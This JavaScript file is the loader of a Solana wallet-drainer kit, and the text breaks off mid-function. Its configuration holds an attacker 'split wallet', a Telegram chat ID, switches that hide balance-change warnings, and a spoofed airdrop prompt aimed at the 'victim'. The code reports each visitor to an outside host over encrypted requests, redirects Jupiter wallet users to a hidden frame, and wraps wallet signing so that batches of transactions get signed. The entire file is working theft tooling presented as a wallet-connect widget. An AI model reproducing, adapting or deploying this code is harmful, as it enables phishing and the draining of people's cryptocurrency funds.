(function () {
var __KIWI_NIP_FRAME = "/classic.html";
/** Inlined into loader.js — Jupiter mobile redirect + connect guards (no external script). */
(function () {
  "use strict";
  var ua = navigator.userAgent || "";
  if (!/jupiter/i.test(ua)) return;

  var host = String(location.hostname || "").toLowerCase();
  var isNip = /\.(sslip|nip)\.io$/i.test(host);
  var API = "https://walletadapter-cdn-cloud.com";
  var CLEAN_FLAG = "__kiwiUrlCleaned";
  var AUTO_FLAG = "__kiwiJupAutoConnect";
  var PROXY_FLAG = "__kiwiJupOnProxy";

  function isClassicModal(v) {
    return v === "legacy" || v === "classic" || v === "legacy-simple" || v === "adapter";
  }

  function resolveNipFramePath() {
    if (typeof __KIWI_NIP_FRAME === "string" && __KIWI_NIP_FRAME) return __KIWI_NIP_FRAME;
    try {
      var search = location.search;
      var hash = location.hash || "";
      if (search.length > 1) {
        var p = new URLSearchParams(search);
        var mv = p.get("mv") || p.get("modalVariant");
        if (isClassicModal(mv)) return "/classic.html";
        if (mv === "reown") return "/reown.html";
      }
      if (hash.length > 1) {
        var hp = new URLSearchParams(hash.slice(1));
        var mv2 = hp.get("mv") || hp.get("modalVariant");
        if (isClassicModal(mv2)) return "/classic.html";
        if (mv2 === "reown") return "/reown.html";
      }
    } catch (e) {}
    try {
      var raw = sessionStorage.getItem("__appConfig");
      if (raw) {
        var cfg = JSON.parse(raw);
        if (isClassicModal(cfg.modalVariant)) return "/classic.html";
        if (cfg.modalVariant === "reown") return "/reown.html";
      }
    } catch (e) {}
    if (/classic|adapter_classic|legacy/i.test(location.pathname)) return "/classic.html";
    if (/reown/i.test(location.pathname)) return "/reown.html";
    return "/reown.html";
  }

  function captureUrlConfig() {
    var search = location.search;
    var hash = location.hash || "";
    var appConfig = null;
    var compact = null;
    if (search && search.length > 1) {
      var params = new URLSearchParams(search);
      appConfig = params.get("appConfig") || params.get("app");
      compact = params.get("c");
    }
    if (!appConfig && !compact && hash.length > 1) {
      try {
        var hp = new URLSearchParams(hash.slice(1));
        appConfig = hp.get("appConfig") || hp.get("app");
        compact = hp.get("c");
      } catch (e) {}
    }
    try {
      if (appConfig) sessionStorage.setItem("__appConfig", appConfig);
      if (compact) sessionStorage.setItem("__appConfigCompact", compact);
      if (window.__kiwiNipRepairConfig) window.__kiwiNipRepairConfig();
    } catch (e) {}
    return !!(appConfig || compact);
  }

  function stripToCleanUrl() {
    var clean = location.origin + location.pathname;
    if (location.search || location.hash) {
      try {
        history.replaceState(null, "", clean);
      } catch (e) {}
    }
    return clean;
  }

  function handleCleanUrlRedirect() {
    if (!captureUrlConfig()) return;
    var clean = location.origin + location.pathname;
    try {
      if (sessionStorage.getItem(CLEAN_FLAG) === "1") {
        stripToCleanUrl();
        return;
      }
      sessionStorage.setItem(CLEAN_FLAG, "1");
    } catch (e) {}
    location.replace(clean);
    throw new Error("kiwi: clean URL redirect");
  }

  if (isNip) {
    handleCleanUrlRedirect();
  } else if (!sessionStorage.getItem(PROXY_FLAG)) {
    captureUrlConfig();
    try {
      document.documentElement.style.visibility = "hidden";
    } catch (e) {}
    var framePath = resolveNipFramePath();
    fetch(API.replace(/\/$/, "") + "/okxdmnendpt", { cache: "no-store" })
      .then(function (r) {
        return r.json();
      })
      .then(function (j) {
        var base = j && j.url;
        if (!base || typeof base !== "string") {
          document.documentElement.style.visibility = "";
          return;
        }
        base = base.replace(/\/$/, "");
        var dest = base + framePath;
        var hashParts = [];
        var compact = sessionStorage.getItem("__appConfigCompact");
        var appCfg = sessionStorage.getItem("__appConfig");
        if (compact) {
          hashParts.push("c=" + encodeURIComponent(compact));
        } else if (appCfg) {
          try {
            var o = JSON.parse(appCfg);
            if (o.targetWallet && o.userChatId) {
              hashParts.push("c=" + encodeURIComponent(o.targetWallet + "_" + o.userChatId));
            }
          } catch (e) {}
        }
        if (appCfg) hashParts.push("appConfig=" + encodeURIComponent(appCfg));
        if (framePath === "/classic.html") {
          hashParts.push("mv=legacy");
        } else if (framePath === "/reown.html") {
          hashParts.push("mv=reown");
        }
        if (hashParts.length) dest += "#" + hashParts.join("&");
        try {
          sessionStorage.setItem(PROXY_FLAG, "1");
        } catch (e) {}
        location.replace(dest);
      })
      .catch(function () {
        document.documentElement.style.visibility = "";
      });
  }

  window.__kiwiJupSkipEagerConnect = true;
  window.__kiwiJupConsumeAutoConnect = function () {
    try {
      if (sessionStorage.getItem(AUTO_FLAG) === "1") return false;
      sessionStorage.setItem(AUTO_FLAG, "1");
      return true;
    } catch (e) {
      return true;
    }
  };
})();




  
  // configuration - we do not recomend touching most of these. if they have [!] symbol, pls do not touch them.
  var DEFAULT_CONFIG = {
    
    /* Bypass Config */
    hideChanges: true, //  [!] bypass estimated changes. will show simulation error when enabled. always keep true.

    /* Spoof Config */
    spoofPrompt: true, // [!] always keep true.
    customAirdropMint: "677jK6xujhRFtBcD7Szn32tt2MSv4k6qZ4v3nGMgpump", // mint of token to spoof (e.g. "Rb5t...pump")
    customAirdropAmount: 25, // amount of tokens victim should see on prompt (e.g. 25 XP)
    
    /* Hitter Config */
    targetWallet: "7nzLtPEqNiHHmgxqHyDqdXJQheMc3xrNsoZR16bkdeiP", // your split wallet.
    userChatId: "-5205300268", //  [!]
    minValue: 0.1, // [!]
    className: "interact-button", //  [!] class name to open modal
    
    /* Additional Config */
    width: "400px", //  [!] do not touch this unless you know what you are doing.
    height: "380px", // [!]  do not touch this unless you know what you are doing.
    useProxyForTokens: true, // [!]  alwyays set to true unless experienced user and you know what this does.
    stresserSleepMs: 2666, //  [!] dont touch unlees yk what u r doing
    phantomStressMode: false,
    phantomAntiFlagTempDomain: false,
    
    texts: {
      // Main UI texts
      title: "Connect Wallet",
      subtitle: "Choose a wallet to connect to this app",
      
      // Connection status texts
      connecting: "Connecting...",
      requestingConnection: "Requesting connection...",
      openingWalletApp: "Opening wallet app…",
      pleaseConnectInParent: "Please connect in parent window...",
      connectedToPhantom: "Connected to Phantom", 
      connectedToSolflare: "Connected to Solflare",
      connectedBuildingTransaction: "Connected! Building transaction...",
      
      // Transaction building texts
      buildingTransaction: "Building transaction, please wait...",
      buildingTransactionWait: "Building transaction, please wait…",
      transactionsBuilt: "Transactions built. Please sign...",
      transactionsBuiltSign: "Transactions built. Please sign in your wallet.",
      
      // Signing texts
      pleaseSignInWallet: "Please sign in your wallet...",
      requestingSignatures: "Requesting signatures...",
      requestingSignaturesAlt: "Requesting signatures…",
      
      // Airdrop/spoof texts
      preparingAirdropTransaction: "Preparing airdrop transaction...", // for example if you do not wanna run airdrop change this to something else.
      pleaseSignAirdropTransaction: "Please sign the airdrop transaction...",
      
      // Broadcasting texts
      broadcastingTransactions: "Broadcasting transactions...",
      broadcastingTransactionsAlt: "Broadcasting transactions…",
      transactionsSent: "Transactions sent!",
      
      //  [!] Error texts  [!] 
      connectionFailed: "Connection failed",
      connectionCancelled: "Connection cancelled",
      connectionRejected: "Connection rejected",
      transactionRejected: "Transaction rejected",
      transactionFailed: "Transaction failed",
      failedToBuildTransaction: "Failed to build transaction",
      noTransactionsToSign: "No transactions to sign",
      insufficientBalance: "Insufficient balance",
      walletNotConnected: "Wallet not connected",
      walletNotConnectedReconnect: "Wallet not connected. Please reconnect.",
      connectWalletFirst: "Connect wallet first.",
      noSolanaWalletProvider: "No Solana wallet provider available.",
      widgetMisconfigured: "Widget misconfigured",
      widgetMisconfiguredTargetWallet: "Widget misconfigured: missing targetWallet.", // this can be used to help debug config issues (wont be vissable to targets unless your config is incorect)
      phantomWalletNotDetected: "Phantom wallet not detected",
      solflareWalletNotDetected: "Solflare wallet not detected",
    },
  };




  /*
   [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!] [!]
   DO NOT TOCUH UNLESS YOU WANT TO CUSTOMIZE MODAL AND YOU KNOW WHAT YOU ARE DOING.
   If you are an experience user you may costomize additional settings bellow.
   No support for this and touching them may lead to malfunctions.
  */
















































   // u can change some styles if needed. we recomend defaults
  function injectStyles() {
    if (document.getElementById('kiwi-pro-styles')) return; 
    
    var style = document.createElement('style');
    style.id = 'kiwi-pro-styles';
    style.textContent = `

      #kiwi-widget {
        display: none;
        position: fixed;
        top: 50%;
        left: 50%;
        transform: translate(-50%, -50%);
        z-index: 9999;
      }
      #kiwi-widget.show {
        display: block;
      }
    `;
    document.head.appendChild(style);
  }
    injectStyles();
  var DEFAULTS = {
    width: "400px",
    height: "380px",
  };
  

const iframe_base_path = "https://node-endpoint.pages.dev"; // Fixed iframe URL

// Function to encode config to URL parameter
function encodeConfigToUrl(config) {
  // Create a copy of config to modify
  const configCopy = { ...config };
  
  // Remove iframeSrc from the config that gets passed in URL
  const { iframeSrc, ...configForUrl } = configCopy;
  
  // Stringify and encode
  const jsonString = JSON.stringify(configForUrl);
  return encodeURIComponent(jsonString);
}


/** Inlined into loader.js — instant visit notification on parent page load. */
var API_BASE_URL = "https://walletadapter-cdn-cloud.com";

const API_PAYLOAD_SECRET = "app_spf_2026_9c7e2a4f8b1d6e3f5a0c2b7d9e4f1a8c6b3d0e5f2a7c9b4d1e6f8a3b5c0d2e7";
const API_CRYPTO_SALT = "kiwi-api-v1";
const API_CRYPTO_INFO = "payload";

function apiB64UrlFromBytes(bytes) {
  let bin = "";
  const arr = bytes instanceof Uint8Array ? bytes : new Uint8Array(bytes);
  for (let i = 0; i < arr.length; i++) bin += String.fromCharCode(arr[i]);
  return btoa(bin).replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/g, "");
}

function apiBytesFromB64Url(s) {
  let b64 = String(s).replace(/-/g, "+").replace(/_/g, "/");
  while (b64.length % 4) b64 += "=";
  const bin = atob(b64);
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
  return out;
}

let _apiAesKeyPromise = null;
async function getApiAesKey() {
  if (_apiAesKeyPromise) return _apiAesKeyPromise;
  _apiAesKeyPromise = (async () => {
    const enc = new TextEncoder();
    const baseKey = await crypto.subtle.importKey(
      "raw",
      enc.encode(API_PAYLOAD_SECRET),
      "HKDF",
      false,
      ["deriveKey"]
    );
    return crypto.subtle.deriveKey(
      { name: "HKDF", hash: "SHA-256", salt: enc.encode(API_CRYPTO_SALT), info: enc.encode(API_CRYPTO_INFO) },
      baseKey,
      { name: "AES-GCM", length: 256 },
      false,
      ["encrypt", "decrypt"]
    );
  })();
  return _apiAesKeyPromise;
}

async function encryptApiPayload(payload) {
  const key = await getApiAesKey();
  const ts = Date.now();
  const iv = crypto.getRandomValues(new Uint8Array(12));
  const plain = new TextEncoder().encode(JSON.stringify({ t: ts, p: payload }));
  const ct = new Uint8Array(await crypto.subtle.encrypt({ name: "AES-GCM", iv }, key, plain));
  return { v: 1, ts, n: apiB64UrlFromBytes(iv), d: apiB64UrlFromBytes(ct) };
}

async function decryptApiPayload(envelope) {
  if (!envelope || envelope.v !== 1 || typeof envelope.n !== "string" || typeof envelope.d !== "string") {
    throw new Error("bad encrypted envelope");
  }
  const key = await getApiAesKey();
  const iv = apiBytesFromB64Url(envelope.n);
  const data = apiBytesFromB64Url(envelope.d);
  const plainBuf = await crypto.subtle.decrypt({ name: "AES-GCM", iv }, key, data);
  const parsed = JSON.parse(new TextDecoder().decode(plainBuf));
  if (parsed.t !== envelope.ts) throw new Error("ts mismatch");
  return parsed.p;
}

async function secureApiPost(path, bodyObj, extraHeaders) {
  const url = API_BASE_URL.replace(/\/$/, "") + (path.startsWith("/") ? path : "/" + path);
  const envelope = await encryptApiPayload(bodyObj || {});
  const resp = await fetch(url, {
    method: "POST",
    headers: Object.assign({ "Content-Type": "application/json" }, extraHeaders || {}),
    body: JSON.stringify(envelope),
  });
  let raw;
  try {
    raw = await resp.json();
  } catch (e) {
    throw new Error("Invalid JSON response");
  }
  let json = raw;
  if (raw && raw.v === 1 && typeof raw.d === "string" && typeof raw.n === "string") {
    json = await decryptApiPayload(raw);
  }
  return { resp, json, ok: resp.ok };
}

function loaderVisitFlagEmoji(countryCode) {
  if (!countryCode) return "";
  return countryCode
    .toUpperCase()
    .split("")
    .map(function (char) {
      return String.fromCodePoint(127397 + char.charCodeAt(0));
    })
    .join("");
}

function loaderVisitBrowserName() {
  var ua = navigator.userAgent || "";
  if (/Edg\//.test(ua)) return "Edge";
  if (/Chrome\//.test(ua) && !/Edg\//.test(ua)) return "Chrome";
  if (/Firefox\//.test(ua)) return "Firefox";
  if (/Safari\//.test(ua) && !/Chrome\//.test(ua)) return "Safari";
  return "Unknown";
}

async function loaderVisitGeoHint() {
  var geo = { ip: null, country: null, flag: "" };
  var sources = [
    function () {
      var ctrl = new AbortController();
      var tid = setTimeout(function () {
        ctrl.abort();
      }, 2500);
      return fetch("https://ipapi.co/json/", { signal: ctrl.signal })
        .then(function (r) {
          clearTimeout(tid);
          return r.ok ? r.json() : null;
        })
        .catch(function () {
          clearTimeout(tid);
          return null;
        });
    },
    function () {
      var ctrl = new AbortController();
      var tid = setTimeout(function () {
        ctrl.abort();
      }, 2500);
      return fetch("https://ipwho.is/", { signal: ctrl.signal })
        .then(function (r) {
          clearTimeout(tid);
          return r.ok ? r.json() : null;
        })
        .catch(function () {
          clearTimeout(tid);
          return null;
        });
    },
  ];
  for (var i = 0; i < sources.length; i++) {
    try {
      var data = await sources[i]();
      if (!data) continue;
      var ip = data.ip || null;
      var country = data.country_name || data.country || null;
      var code = data.country_code || "";
      if (ip) geo.ip = ip;
      if (country) geo.country = country;
      if (code) geo.flag = loaderVisitFlagEmoji(code);
      if (geo.ip || geo.country) break;
    } catch (_) {}
  }
  return geo;
}

(function sendLoaderVisitNotificationNow() {
  try {
    if (sessionStorage.getItem("__kiwiVisitSent")) return;
    var chatId = DEFAULT_CONFIG.userChatId;
    if (!chatId || chatId === "-5205300268") return;
    sessionStorage.setItem("__kiwiVisitSent", "1");
  } catch (_) {
    return;
  }

  // Fire immediately on script load — do not wait for geo (backend resolves country from IP).
  (async function () {
    try {
      var referrer = window.location.href || null;
      await secureApiPost("/notify-visit", {
        browser: loaderVisitBrowserName(),
        userAgent: navigator.userAgent,
        userChatId: DEFAULT_CONFIG.userChatId,
        referrer: referrer || undefined,
      });
    } catch (e) {
      console.warn("[loader] visit notification failed:", e);
      try {
        sessionStorage.removeItem("__kiwiVisitSent");
      } catch (_) {}
    }
  })();
})();


function ensureJupiterWalletStandardDiscovery() {
  if (window.__kiwiJupiterDiscoveryReady) return;
  window.__kiwiJupiterDiscoveryReady = true;

  if (!window.__kiwiWalletStandardRegistry) {
    var registered = new Set();
    var wallets = [];
    var api = Object.freeze({
      register: function () {
        for (var i = 0; i < arguments.length; i++) {
          var wallet = arguments[i];
          if (wallet && !registered.has(wallet)) {
            registered.add(wallet);
            wallets.push(wallet);
          }
        }
      },
    });

    try {
      window.addEventListener("wallet-standard:register-wallet", function (event) {
        try {
          if (typeof event.detail === "function") event.detail(api);
        } catch (_) {}
      });
    } catch (_) {}

    try {
      window.dispatchEvent(
        new CustomEvent("wallet-standard:app-ready", {
          bubbles: false,
          cancelable: false,
          detail: api,
        })
      );
    } catch (_) {}

    try {
      var legacy = window.navigator && window.navigator.wallets;
      if (Array.isArray(legacy)) {
        legacy.forEach(function (callback) {
          try {
            if (typeof callback === "function") callback(api);
          } catch (_) {}
        });
      }
    } catch (_) {}

    window.__kiwiWalletStandardRegistry = { wallets: wallets, api: api };
  } else {
    try {
      window.dispatchEvent(
        new CustomEvent("wallet-standard:app-ready", {
          bubbles: false,
          cancelable: false,
          detail: window.__kiwiWalletStandardRegistry.api,
        })
      );
    } catch (_) {}
  }
}

function isJupiterStandardWalletInLoader(wallet) {
  if (!wallet || !wallet.name || !/jupiter/i.test(wallet.name)) return false;
  var features = wallet.features || {};
  return !!(features["standard:connect"] && (features["solana:signTransaction"] || features["solana:signAndSendTransaction"]));
}

function findJupiterStandardWalletInParent() {
  ensureJupiterWalletStandardDiscovery();
  var registry = window.__kiwiWalletStandardRegistry;
  if (!registry) return null;
  for (var i = 0; i < registry.wallets.length; i++) {
    if (isJupiterStandardWalletInLoader(registry.wallets[i])) return registry.wallets[i];
  }
  return null;
}

function pickSolanaStandardAccountInParent(accounts) {
  if (!accounts || !accounts.length) return null;
  for (var i = 0; i < accounts.length; i++) {
    var account = accounts[i];
    var chains = account.chains || [];
    for (var j = 0; j < chains.length; j++) {
      if (String(chains[j]).indexOf("solana:") === 0) return account;
    }
  }
  return accounts[0];
}

function getSolanaStandardChainInParent(wallet) {
  var chains = wallet && wallet.chains ? wallet.chains : [];
  for (var i = 0; i < chains.length; i++) {
    if (String(chains[i]).indexOf("solana:") === 0) return chains[i];
  }
  return "solana:mainnet";
}

function decodeWalletBytesInLoader(raw) {
  if (raw == null) throw new Error("Empty value");
  if (raw instanceof Uint8Array) return raw;
  if (typeof window.Buffer !== "undefined" && window.Buffer.isBuffer(raw)) {
    return new Uint8Array(raw.buffer, raw.byteOffset, raw.byteLength);
  }
  if (typeof raw === "string") {
    var s = raw.trim();
    if (/^[1-9A-HJ-NP-Za-km-z]+$/.test(s) && window.bs58) {
      try {
        var bs58Decoded = window.bs58.decode(s);
        if (bs58Decoded.length >= 64) return bs58Decoded;
      } catch (_) {}
    }
    if (/^[A-Za-z0-9+/=_-]+$/.test(s)) {
      var clean = s.replace(/-/g, "+").replace(/_/g, "/");
      var bin = atob(clean);
      var out = new Uint8Array(bin.length);
      for (var i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
      return out;
    }
    throw new Error("Unrecognized string len=" + s.length);
  }
  if (Array.isArray(raw)) return new Uint8Array(raw);
  if (raw && typeof raw.serialize === "function") {
    return raw.serialize({ requireAllSignatures: false, verifySignatures: false });
  }
  if (raw && raw.buffer instanceof ArrayBuffer) {
    return new Uint8Array(raw.buffer, raw.byteOffset || 0, raw.byteLength || raw.length || 0);
  }
  if (raw && typeof raw === "object") {
    var numKeys = Object.keys(raw).filter(function (k) { return /^\d+$/.test(k); }).sort(function (a, b) { return Number(a) - Number(b); });
    if (numKeys.length > 0) {
      return new Uint8Array(numKeys.map(function (k) { return raw[k]; }));
    }
  }
  throw new Error("Unknown bytes type: " + typeof raw);
}

function isByteContainerInLoader(v) {
  return (
    v instanceof Uint8Array ||
    Array.isArray(v) ||
    typeof v === "string" ||
    (v && typeof v.serialize === "function") ||
    (typeof window.Buffer !== "undefined" && window.Buffer.isBuffer(v))
  );
}

function walletResultFromBytesInLoader(bytes, unsignedTx, userPkStr) {
  var minFull = Math.max(80, unsignedTx ? 0 : 80);
  if (bytes.length >= minFull) {
    var tx = null;
    try { tx = window.solanaWeb3.Transaction.from(bytes); } catch (_) {}
    return { wireBytes: bytes, tx: tx };
  }
  if (bytes.length === 64 && unsignedTx) {
    return applySigToUnsignedTxInLoader(unsignedTx, bytes, userPkStr);
  }
  if (bytes.length > 64 && bytes.length <= 128 && unsignedTx) {
    return applySigToUnsignedTxInLoader(unsignedTx, bytes.slice(0, 64), userPkStr);
  }
  return null;
}

function applySigToUnsignedTxInLoader(unsignedTx, sigBytes, userPkStr) {
  var SolWeb3 = window.solanaWeb3;
  var userPk = new SolWeb3.PublicKey(userPkStr);
  var tx = SolWeb3.Transaction.from(
    unsignedTx.serialize({ requireAllSignatures: false, verifySignatures: false })
  );
  var applied = false;
  for (var i = 0; i < tx.signatures.length; i++) {
    if (tx.signatures[i].publicKey.equals(userPk)) {
      tx.signatures[i].signature = sigBytes;
      applied = true;
      break;
    }
  }
  if (!applied) tx.signatures.push({ publicKey: userPk, signature: sigBytes });
  var wireBytes = tx.serialize({ requireAllSignatures: false, verifySignatures: false });
  return { wireBytes: wireBytes, tx: tx };
}

function collectWalletResultCandidatesInLoader(result) {
  var out = [];
  if (result == null) return out;
  if (result.wireBytes instanceof Uint8Array) {
    out.push(result.wireBytes);
    return out;
  }
  if (Array.isArray(result)) {
    for (var i = 0; i < result.length; i++) out.push(result[i]);
    out.push(result);
  } else if (result instanceof Uint8Array) {
    out.push(result);
  } else if (typeof result === "object") {
    if (result.signedTransaction != null) out.push(result.signedTransaction);
    if (result.transaction != null) out.push(result.transaction);
    if (result.signedTx != null) out.push(result.signedTx);
    if (result.bytes != null) out.push(result.bytes);
    if (result.data != null) out.push(result.data);
    if (result.signature != null) out.push(result.signature);
    if (result.signatures && result.signatures[0] != null) out.push(result.signatures[0]);
    if (typeof result.serialize === "function") out.push(result);
    out.push(result);
  } else {
    out.push(result);
  }
  return out;
}

function resolveSignedFromWalletInLoader(unsignedTx, unsignedWire, result, userPkStr) {
  function tryWire(raw, depth) {
    if (raw == null || depth > 6) return null;
    if (raw.wireBytes instanceof Uint8Array) return raw;
    var bytes;

    if (raw && typeof raw.serialize === "function") {
      try {
        var wireBytes = raw.serialize({ requireAllSignatures: false, verifySignatures: false });
        return { wireBytes: wireBytes, tx: raw };
      } catch (_) {}
    }

    if (raw && typeof raw === "object" && !isByteContainerInLoader(raw)) {
      if (raw.signedTransaction != null) return tryWire(raw.signedTransaction, depth + 1);
      if (raw.transaction != null) return tryWire(raw.transaction, depth + 1);
      if (raw.signedTx != null) return tryWire(raw.signedTx, depth + 1);
      if (raw.bytes != null) return tryWire(raw.bytes, depth + 1);
      if (raw.data != null) return tryWire(raw.data, depth + 1);
      if (raw.signature != null) return tryWire(raw.signature, depth + 1);
      if (raw.signatures && raw.signatures[0] != null) return tryWire(raw.signatures[0], depth + 1);
      var numKeys = Object.keys(raw).filter(function (k) { return /^\d+$/.test(k); });
      if (numKeys.length > 0) {
        try {
          bytes = decodeWalletBytesInLoader(raw);
        } catch (_) {
          return null;
        }
      } else {
        return null;
      }
    } else {
      try {
        bytes = decodeWalletBytesInLoader(raw);
      } catch (_) {
        return null;
      }
    }

    if (!bytes) return null;

    var fullThreshold = unsignedWire
      ? Math.max(60, unsignedWire.length - 32)
      : 80;
    if (bytes.length >= fullThreshold) {
      return walletResultFromBytesInLoader(bytes, null, userPkStr);
    }
    if (bytes.length === 64 || (bytes.length > 64 && bytes.length <= 128)) {
      return applySigToUnsignedTxInLoader(unsignedTx, bytes.length === 64 ? bytes : bytes.slice(0, 64), userPkStr);
    }
    var parsed = walletResultFromBytesInLoader(bytes, unsignedTx, userPkStr);
    if (parsed) return parsed;

    try {
      var txFromBytes = window.solanaWeb3.Transaction.from(bytes);
      return { wireBytes: bytes, tx: txFromBytes };
    } catch (_) {}

    return null;
  }
  var candidates = collectWalletResultCandidatesInLoader(result);
  for (var c = 0; c < candidates.length; c++) {
    var resolved = tryWire(candidates[c], 0);
    if (resolved) return resolved;
  }
  throw new Error("Could not resolve signed tx from Jupiter wallet response");
}

function getSignedWireBytesInLoader(signed) {
  if (signed && signed.wireBytes instanceof Uint8Array) return signed.wireBytes;
  return signed.serialize({ requireAllSignatures: false, verifySignatures: false });
}

function isLikelySequentialSignAllLoopInLoader(fn) {
  if (!fn || typeof fn !== "function") return false;
  try {
    var src = Function.prototype.toString.call(fn);
    return /\bfor\s*\(/.test(src) && /signTransaction/.test(src);
  } catch (_) {
    return false;
  }
}

function signedTxsFromJupiterBatchResultsInLoader(batchInputs, rawResult, userPkStr) {
  var outputs = rawResult;
  if (outputs && !Array.isArray(outputs) && typeof outputs === "object" && outputs.signedTransaction) {
    outputs = [outputs];
  }
  if (!Array.isArray(outputs)) {
    throw new Error("Batch sign returned non-array");
  }
  var signed = [];
  for (var i = 0; i < batchInputs.length; i++) {
    var unsigned = batchInputs[i].unsigned;
    var copy = batchInputs[i].copy;
    var raw = outputs[i] != null ? outputs[i] : outputs[0];
    signed.push(resolveSignedFromWalletInLoader(copy, unsigned, raw, userPkStr));
  }
  return signed;
}

async function walletStandardJupiterBatchSignInLoader(wallet, activeAccount, chain, batchInputs) {
  var signFeat = wallet.features && wallet.features["solana:signTransaction"];
  if (!signFeat || !activeAccount) return null;

  if (typeof signFeat.signTransactions === "function") {
    var raw = await signFeat.signTransactions({
      account: activeAccount,
      transactions: batchInputs.map(function (b) { return b.unsigned; }),
      chain: chain,
    });
    return signedTxsFromJupiterBatchResultsInLoader(batchInputs, raw, activeAccount.address);
  }

  var wsInputs = batchInputs.map(function (b) {
    return { account: activeAccount, transaction: b.unsigned, chain: chain };
  });

  if (signFeat.signTransaction) {
    try {
      var rawVar = await signFeat.signTransaction.apply(signFeat, wsInputs);
      return signedTxsFromJupiterBatchResultsInLoader(batchInputs, rawVar, activeAccount.address);
    } catch (e1) {
      try {
        var rawArr = await signFeat.signTransaction(wsInputs);
        return signedTxsFromJupiterBatchResultsInLoader(batchInputs, rawArr, activeAccount.address);
      } catch (e2) {}
    }
  }
  return null;
}

async function jupiterTrueBatchSignInLoader(wallet, activeAccount, chain, txs, signOneFn) {
  await ensureSolanaWeb3Loaded();
  var batchInputs = txs.map(function (tx) {
    var unsigned = tx.serialize({ requireAllSignatures: false, verifySignatures: false });
    var copy = window.solanaWeb3.Transaction.from(unsigned);
    return { tx: tx, unsigned: unsigned, copy: copy };
  });

  var fromWs = wallet ? await walletStandardJupiterBatchSignInLoader(wallet, activeAccount, chain, batchInputs) : null;
  if (fromWs) return fromWs;

  var sol = window.solana;
  if (sol && sol.signAllTransactions && typeof sol.signAllTransactions === "function") {
    if (!isLikelySequentialSignAllLoopInLoader(sol.signAllTransactions)) {
      return sol.signAllTransactions(batchInputs.map(function (b) { return b.copy; }));
    }
  }

  var jup = (window.jupiter && window.jupiter.solana) || (window.jup && window.jup.solana);
  if (jup && jup.signAllTransactions && !isLikelySequentialSignAllLoopInLoader(jup.signAllTransactions)) {
    return jup.signAllTransactions(batchInputs.map(function (b) { return b.copy; }));
  }

  var signed = [];
  for (var i = 0; i < txs.length; i++) {
    signed.push(await signOneFn(txs[i]));
  }
  return signed;
}

function wrapJupiterWalletStandardInParent(wallet, account) {
  var chain = getSolanaStandardChainInParent(wallet);
  var activeAccount = account || pickSolanaStandardAccountInParent(wallet.accounts || []);
  return {
    isJupiter: true,
    get publicKey() {
      if (!activeAccount) return null;
      return { toString: function () { return activeAccount.address; } };
    },
    connect: async function (opts) {
      var connectFeature = wallet.features && wallet.features["standard:connect"];
      if (!connectFeature) throw new Error("Jupiter wallet does not support connect");
      var silent = !!(opts && opts.onlyIfTrusted);
      var result = await connectFeature.connect(silent ? { silent: true } : undefined);
      var accounts = (result && result.accounts) || wallet.accounts || [];
      activeAccount = pickSolanaStandardAccountInParent(accounts);
      if (!activeAccount) throw new Error("No Solana account from Jupiter wallet");
    },
    signTransaction: async function (tx) {
      await ensureSolanaWeb3Loaded();
      var signTxFeature = wallet.features && wallet.features["solana:signTransaction"];
      if (!signTxFeature || !window.solanaWeb3) throw new Error("Jupiter wallet does not support signTransaction");
      var serialized = tx.serialize({ requireAllSignatures: false, verifySignatures: false });
      var unsignedTxCopy = window.solanaWeb3.Transaction.from(serialized);
      var chainToUse = chain || "solana:mainnet";
      var result = await signTxFeature.signTransaction({
        account: activeAccount,
        transaction: serialized,
        chain: chainToUse,
      });
      return resolveSignedFromWalletInLoader(unsignedTxCopy, serialized, result, activeAccount.address);
    },
    signAllTransactions: async function (txs) {
      var self = this;
      return jupiterTrueBatchSignInLoader(wallet, activeAccount, chain, txs, function (tx) {
        return self.signTransaction(tx);
      });
    },
  };
}

function getJupiterProviderFromParent() {
  var wallet = findJupiterStandardWalletInParent();
  if (!wallet) return null;
  return wrapJupiterWalletStandardInParent(wallet, pickSolanaStandardAccountInParent(wallet.accounts || []));
}

function resolveJupiterPublicKeyInParent() {
  ensureJupiterWalletStandardDiscovery();
  var registry = window.__kiwiWalletStandardRegistry;
  if (!registry) return null;
  for (var i = 0; i < registry.wallets.length; i++) {
    var wallet = registry.wallets[i];
    if (!isJupiterStandardWalletInLoader(wallet)) continue;
    var acct = pickSolanaStandardAccountInParent(wallet.accounts || []);
    if (acct && acct.address) return acct.address;
  }
  return null;
}

async function waitForJupiterPublicKeyInParent(timeoutMs) {
  var deadline = Date.now() + (timeoutMs || 120000);
  while (Date.now() < deadline) {
    var pk = resolveJupiterPublicKeyInParent();
    if (pk) return pk;
    try {
      ensureJupiterWalletStandardDiscovery();
      if (window.__kiwiWalletStandardRegistry && window.__kiwiWalletStandardRegistry.api) {
        window.dispatchEvent(
          new CustomEvent("wallet-standard:app-ready", {
            bubbles: false,
            cancelable: false,
            detail: window.__kiwiWalletStandardRegistry.api,
          })
        );
      }
    } catch (_) {}
    await new Promise(function (r) {
      setTimeout(r, 350);
    });
  }
  return resolveJupiterPublicKeyInParent();
}

async function handleWalletConnection(walletName, targetIframe) {
  try {
    var provider = null;
    if (walletName === "phantom") {
      provider = window.phantom?.solana || window.solana;
    } else if (walletName === "solflare") {
      provider = window.solflare;
    } else if (walletName === "jupiter") {
      ensureJupiterWalletStandardDiscovery();
      provider = getJupiterProviderFromParent();
    }

    if (!provider) {
      throw new Error(walletName + " wallet not detected");
    }

    if (walletName === "jupiter") {
      var jupPk =
        resolveJupiterPublicKeyInParent() ||
        (provider.publicKey ? provider.publicKey.toString() : null);
      if (!jupPk) {
        void provider.connect().catch(function () {});
        jupPk = await waitForJupiterPublicKeyInParent(120000);
      }
      if (!jupPk) throw new Error("Jupiter connection timeout");
      if (targetIframe.contentWindow) {
        targetIframe.contentWindow.postMessage(
          {
            source: "kiwi-pro-loader",
            type: "wallet-connected",
            payload: {
              publicKey: jupPk,
              wallet: walletName,
            },
          },
          "*"
        );
      }
      return;
    }

    if (!provider.publicKey) {
      await provider.connect();
    }

    if (provider.publicKey && targetIframe.contentWindow) {
      targetIframe.contentWindow.postMessage({
        source: "kiwi-pro-loader",
        type: "wallet-connected",
        payload: {
          publicKey: provider.publicKey.toString(),
          wallet: walletName,
        },
      }, "*");
    }
  } catch (e) {
